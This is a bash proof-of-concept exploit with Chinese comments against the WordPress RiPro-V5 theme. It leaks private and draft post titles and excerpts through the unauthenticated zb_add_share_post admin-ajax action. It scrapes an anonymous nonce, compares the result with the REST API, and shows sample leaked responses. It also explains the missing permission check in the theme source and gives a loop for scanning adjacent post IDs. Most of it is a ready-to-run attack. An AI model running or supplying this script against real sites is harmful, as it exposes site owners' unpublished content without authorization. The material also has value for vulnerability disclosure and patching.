#!/usr/bin/env bash
# RiPro-V5 主题 zb_add_share_post 越权读取私有/未公开文章（匿名）
# 前置：WordPress + RiPro-V5；无需账号、无需 Cookie
# 判据：REST 对同一 post_id 返回 401 rest_forbidden / 404，而 admin-ajax 返回 status:1 且 title/desc 非空
# 性质：只读，不改数据；批量遍历时 >=1s/请求

TARGET="${1:-https://TARGET}"
POST_ID="${2:-1}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'
AJAX="$TARGET/wp-admin/admin-ajax.php"

# 0) 指纹 + 匿名 nonce（首页内联 var zb = {..., "ajax_nonce":"xxxxxxxxxx"}）
NONCE=$(curl -s --http1.1 -A "$UA" "$TARGET/" \
  | grep -oE '"ajax_nonce"\s*:\s*"[a-zA-Z0-9]+"' | head -1 | grep -oE '[a-zA-Z0-9]+"$' | tr -d '"')
[ -z "$NONCE" ] && { echo "[-] 未取到 nonce：非 RiPro-V5，或首页 JS 结构已变"; exit 1; }
echo "[+] anonymous nonce = $NONCE"

# 1) 对照组：REST 对私有/草稿返回 401 rest_forbidden（或 404 rest_post_invalid_id）
echo "[*] REST oracle: GET /wp-json/wp/v2/posts/$POST_ID"
curl -s --http1.1 -A "$UA" -w '\n    HTTP %{http_code}\n' "$TARGET/wp-json/wp/v2/posts/$POST_ID" | head -c 400
echo

# 2) 主利用：同一 post_id 走 admin-ajax
echo "[*] admin-ajax: action=zb_add_share_post post_id=$POST_ID"
curl -s --http1.1 -A "$UA" -X POST "$AJAX" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "action=zb_add_share_post&nonce=${NONCE}&post_id=${POST_ID}"
echo

# 3) 负控：不存在的 ID，应 status:1 但 title/desc 为空（排除固定模板回显）
echo "[*] negative control: post_id=999999"
curl -s --http1.1 -A "$UA" -X POST "$AJAX" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "action=zb_add_share_post&nonce=${NONCE}&post_id=999999"
echo

# ---- 原始请求形态 ----
# GET / HTTP/1.1
# Host: TARGET
#   -> 200，内联 JS 含 "ajax_nonce":"<REDACTED_NONCE>"
#
# GET /wp-json/wp/v2/posts/578030 HTTP/1.1
# Host: TARGET
#   -> 401 {"code":"rest_forbidden","message":"抱歉，您不能这么做。","data":{"status":401}}
#
# POST /wp-admin/admin-ajax.php HTTP/1.1
# Host: TARGET
# Content-Type: application/x-www-form-urlencoded
#
# action=zb_add_share_post&nonce=<REDACTED_NONCE>&post_id=578030
#   -> 200 {"status":1,"msg":{"data":{"title":"<私有文章标题>",
#        "desc":"【来源方式】：自购 【资源日期】：2023/06 【文件大小】：2.16G 【时间长度】1小时04分…",
#        "img":"/home/<siteuser>/2026/06/1022.jpg","category":"..."}}}
#
# 缺 nonce 时：{"status":0,"msg":"非法请求"}

# ---- 源码判据（有主题包时）----
# inc/template-ajax.php:1129-1160  add_share_post()
#   check_ajax_referer('zb_ajax','nonce');           // 唯一校验，纯 CSRF 级
#   $post_id = absint($_POST['post_id']);
#   $post = get_post($post_id);                      // 不判 post_status / post_password
#   $title = get_the_title($post);
#   $desc  = wp_trim_words($post->post_content, 92); // 正文前 92 字
#   ... 原样 echo json_encode([...]);
#   // 无 current_user_can('read_post', $post_id)，无作者归属判断
# inc/template-ajax.php load_action():
#   add_action('add_share_post');   // 未传第 4 个参数 type=1 => 同时注册 wp_ajax_ 与 wp_ajax_nopriv_

# ---- 非公开 ID 怎么来 ----
# sitemap / 分类页只给公开 ID；私有/草稿 ID 用相邻区间扫（实测 578006-578045 连续命中），
# 一批 40 个 ID、>=1s 间隔即可，属只读探测。

# ---- 批量示例（只读）----
# for i in $(seq 578006 578045); do
#   printf '%s ' "$i"
#   curl -s --http1.1 -A "$UA" -X POST "$AJAX" \
#     -H 'Content-Type: application/x-www-form-urlencoded' \
#     --data "action=zb_add_share_post&nonce=${NONCE}&post_id=${i}"
#   echo; sleep 1
# done
